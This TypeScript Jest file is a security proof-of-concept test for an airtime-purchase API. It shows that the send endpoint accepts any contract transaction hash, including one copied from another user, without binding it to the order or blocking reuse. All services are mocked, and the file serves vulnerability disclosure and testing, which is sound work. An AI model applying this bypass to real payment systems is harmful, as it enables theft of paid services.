/**
 * SECURITY PoC — Issue #1: /api/airtime/send does not bind a txHash to the order.
 *
 * The verification block (app/api/airtime/send/route.ts) only checks that the
 * transaction succeeded and that the receipt contains *a* log from the Airtime
 * contract address. It never checks:
 *   - that the OrderPaid event's orderRef matches this order
 *   - that the paid amount matches order.amount_usdc
 *   - that the payer matches order.wallet_address
 *   - that this txHash was not already used for another order
 *
 * Consequence: an attacker can create an order and "pay" for it by submitting
 * any already-mined transaction that merely touched the contract (e.g. another
 * user's deposit, copied from Basescan), and airtime is sent for free.
 *
 * This test proves the bypass WITHOUT contacting production: Supabase is mocked,
 * the on-chain receipt is mocked, and the Africa's Talking call is a mocked
 * fetch — so no real airtime is sent and no AT balance is spent. We assert that
 * the endpoint reaches a successful airtime send for a txHash that was never
 * validated against the order, and that the SAME txHash works for a second,
 * unrelated order (no reuse protection).
 */
import { NextRequest } from 'next/server';

const mockOrderSelect = jest.fn();
const mockOrderUpdate = jest.fn().mockResolvedValue({ error: null });
const mockRecentTxSelect = jest.fn().mockResolvedValue({ data: [], error: null });
const mockPriorTxsSelect = jest.fn().mockResolvedValue({ data: [], error: null });
const mockTxInsert = jest.fn().mockResolvedValue({ error: null });

jest.mock('@supabase/supabase-js', () => ({
  createClient: jest.fn(() => ({
    from: jest.fn((table: string) => {
      if (table === 'orders') {
        return {
          select: jest.fn().mockReturnThis(),
          eq: jest.fn().mockReturnThis(),
          single: (...args: unknown[]) => mockOrderSelect(...args),
          update: jest.fn(() => ({ eq: (...args: unknown[]) => mockOrderUpdate(...args) })),
        };
      }
      return {
        select: jest.fn((cols: string) => {
          if (typeof cols === 'string' && cols.includes('created_at')) {
            return {
              eq: jest.fn().mockReturnThis(),
              order: jest.fn().mockReturnThis(),
              limit: (...args: unknown[]) => mockRecentTxSelect(...args),
            };
          }
          return {
            eq: jest.fn().mockReturnThis(),
            in: jest.fn().mockReturnThis(),
            limit: (...args: unknown[]) => mockPriorTxsSelect(...args),
          };
        }),
        insert: (...args: unknown[]) => mockTxInsert(...args),
      };
    }),
  })),
}));

const mockWaitForTransactionReceipt = jest.fn();
jest.mock('viem', () => {
  const actual = jest.requireActual('viem');
  return {
    ...actual,
    createPublicClient: jest.fn(() => ({
      waitForTransactionReceipt: (...args: unknown[]) => mockWaitForTransactionReceipt(...args),
    })),
    createWalletClient: jest.fn(() => ({ writeContract: jest.fn() })),
  };
});
jest.mock('viem/accounts', () => ({
  privateKeyToAccount: jest.fn((pk: string) => ({ address: '0xOperator', privateKey: pk })),
}));

const FAKE_CHAIN = { id: 8453 };
const CONTRACT_ADDRESS = '0xAirtimeContract000000000000000000000001';
jest.mock('@/lib/chains', () => ({
  getChainConfigById: () => ({
    chain: FAKE_CHAIN,
    airtimeContractAddress: CONTRACT_ADDRESS,
    displayName: 'Base',
  }),
}));

function makeRequest(body: unknown) {
  return new NextRequest('http://localhost/api/airtime/send', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(body),
  });
}

// A receipt for SOMEONE ELSE's transaction: it succeeded and touched the
// Airtime contract, but has nothing to do with the attacker's order.
const UNRELATED_CONTRACT_TX = {
  status: 'success',
  logs: [{ address: CONTRACT_ADDRESS }],
};

describe('SECURITY Issue #1 — txHash is not bound to the order', () => {
  const ORIGINAL_ENV = process.env;

  beforeEach(() => {
    jest.resetModules();
    process.env = {
      ...ORIGINAL_ENV,
      NEXT_SUPABASE_URL: 'https://example.supabase.co',
      NEXT_SUPABASE_ANON_KEY: 'anon-key',
      SUPABASE_SERVICE_ROLE_KEY: 'service-key',
      NEXT_AFRICASTALKING_USERNAME: 'topizzy',
      NEXT_AFRICASTALKING_API_KEY: 'at-key',
      NEXT_AFRICASTALKING_URL: 'https://api.africastalking.com/version1/airtime/send',
      OPERATOR_PRIVATE_KEY: '0x' + '1'.repeat(64),
    };
    mockOrderSelect.mockReset();
    mockOrderUpdate.mockReset().mockResolvedValue({ error: null });
    mockRecentTxSelect.mockReset().mockResolvedValue({ data: [], error: null });
    mockPriorTxsSelect.mockReset().mockResolvedValue({ data: [], error: null });
    mockTxInsert.mockReset().mockResolvedValue({ error: null });
    mockWaitForTransactionReceipt.mockReset().mockResolvedValue(UNRELATED_CONTRACT_TX);
    // The AT call is mocked: NO real airtime is sent, NO balance is spent.
    global.fetch = jest.fn().mockResolvedValue({
      ok: true,
      status: 201,
      json: async () => ({ responses: [{ status: 'Sent', requestId: 'ATQid_poc' }] }),
    });
    jest.spyOn(console, 'log').mockImplementation(() => {});
    jest.spyOn(console, 'error').mockImplementation(() => {});
    jest.spyOn(console, 'warn').mockImplementation(() => {});
  });

  afterEach(() => jest.restoreAllMocks());
  afterAll(() => { process.env = ORIGINAL_ENV; });

  async function loadPOST() {
    // eslint-disable-next-line @typescript-eslint/no-require-imports
    const { POST } = require('@/app/api/airtime/send/route');
    return POST as (req: NextRequest) => Promise<Response>;
  }

  it('sends airtime for a large order using an UNRELATED contract txHash (never paid for)', async () => {
    const POST = await loadPOST();

    // Attacker's order: maximum KES airtime, pending, awaiting payment.
    mockOrderSelect.mockResolvedValue({
      data: {
        id: 'victim-order-1',
        order_ref: 'attack01',
        phone_number: '+254700000000',
        amount: 5000, // KES 5000 of airtime
        amount_usdc: 39,
        service_fee_usdc: 0.05,
        status: 'pending',
        currency: 'KES',
        wallet_address: '0xAttackerWallet0000000000000000000000001',
        chain_id: 8453,
      },
      error: null,
    });

    // Attacker submits a txHash copied from Basescan: some other user's deposit.
    const res = await POST(makeRequest({
      orderRef: 'attack01',
      txHash: '0xdeadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeef',
    }));
    const json = await res.json();

    // BUG: the endpoint accepts it and sends airtime.
    expect(res.status).toBe(200);
    expect(json).toEqual({ success: true, requestId: 'ATQid_poc' });
    expect(global.fetch).toHaveBeenCalledTimes(1); // the AT airtime-send call
  });

  it('accepts the SAME txHash again for a second, unrelated order (no reuse protection)', async () => {
    const POST = await loadPOST();

    mockOrderSelect.mockResolvedValue({
      data: {
        id: 'victim-order-2',
        order_ref: 'attack02',
        phone_number: '+254711111111',
        amount: 5000,
        amount_usdc: 39,
        service_fee_usdc: 0.05,
        status: 'pending',
        currency: 'KES',
        wallet_address: '0xAttackerWallet0000000000000000000000001',
        chain_id: 8453,
      },
      error: null,
    });

    const res = await POST(makeRequest({
      orderRef: 'attack02',
      // identical hash as the previous test — already "used"
      txHash: '0xdeadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeef',
    }));
    const json = await res.json();

    expect(res.status).toBe(200);
    expect(json).toEqual({ success: true, requestId: 'ATQid_poc' });
  });
});
